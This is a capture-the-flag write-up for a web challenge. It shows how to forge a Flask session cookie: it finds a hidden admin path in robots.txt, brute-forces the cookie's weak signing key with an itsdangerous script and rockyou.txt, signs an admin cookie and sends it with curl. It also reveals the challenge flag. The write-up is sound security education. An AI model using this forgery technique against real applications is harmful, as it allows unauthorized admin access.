# InIt CTF — Super Cookie (Web, 100 pts)

Web, Flask session forgery. Target `http://172.198.60.104:3000` (gunicorn). The
description said it was a story archive with a restricted admin area, and:
"The cookie is unsafe somewhere."

The flag:

```
InIt{C00k1e_F0rg3ry_1s_Sup3r}
```

`/robots.txt` leaked the hidden admin path right away:

```
Disallow: /admin/8f14e45f-ea9d-4b21-9c6d-62f8f7a6c311
```

Visiting that path dropped a Flask session cookie. It decoded to guest/visitor
and was signed, not encrypted:

```
session=eyJyb2xlIjoiZ3Vlc3QiLCJ1c2VybmFtZSI6InZpc2l0b3IifQ.avhYEg.dN9EVPo6K6BzT6SeIyUmCZjMW4s
→ {"role":"guest","username":"visitor"}   (signed, not encrypted)
```

Here's where I hit some real friction. I reached for `flask-unsign` first, but it
was misbehaving locally, so I wrote my own checker with `itsdangerous` and ran
it against `rockyou.txt`. The exact serializer settings matter (the salt and the
signer kwargs), and I got the setup from the cookie's structure:

```python
from itsdangerous import URLSafeTimedSerializer
s = URLSafeTimedSerializer(secret_key=key, salt='cookie-session',
    signer_kwargs={'key_derivation':'hmac','digest_method':'sha1'})
s.loads(COOKIE)   # try keys; hit after ~17k candidates
```

It hit after roughly 17,000 candidates. The key was **`secret123`**.

With the key, forging an admin session was just dumping the new dict:

```python
s.dumps({"role":"admin","username":"admin"})
# eyJyb2xlIjoiYWRtaW4iLCJ1c2VybmFtZSI6ImFkbWluIn0.avhYSA.k1u5aftM1qhh3nG-Tr5NloWKhhg
```

Then I sent the forged cookie to the admin path:

```bash
curl -s http://172.198.60.104:3000/admin/8f14e45f-ea9d-4b21-9c6d-62f8f7a6c311 \
  -H "Cookie: session=<forged>"     # → Admin panel unlocked + flag
```

Once the HMAC key is weak, `role` is entirely client-authored, so there's nothing
left to bypass.

## What I took from it

- If `flask-unsign` won't cooperate, a direct `itsdangerous` checker with the
  right salt/signer kwargs works fine — the salt and `hmac`/`sha1` settings were
  the whole trick.
- A weak signing key turns every claim in the cookie into a client-side value;
  `role":"admin"` was all it took.
- Always check `robots.txt` — the admin path was handed over there for free.
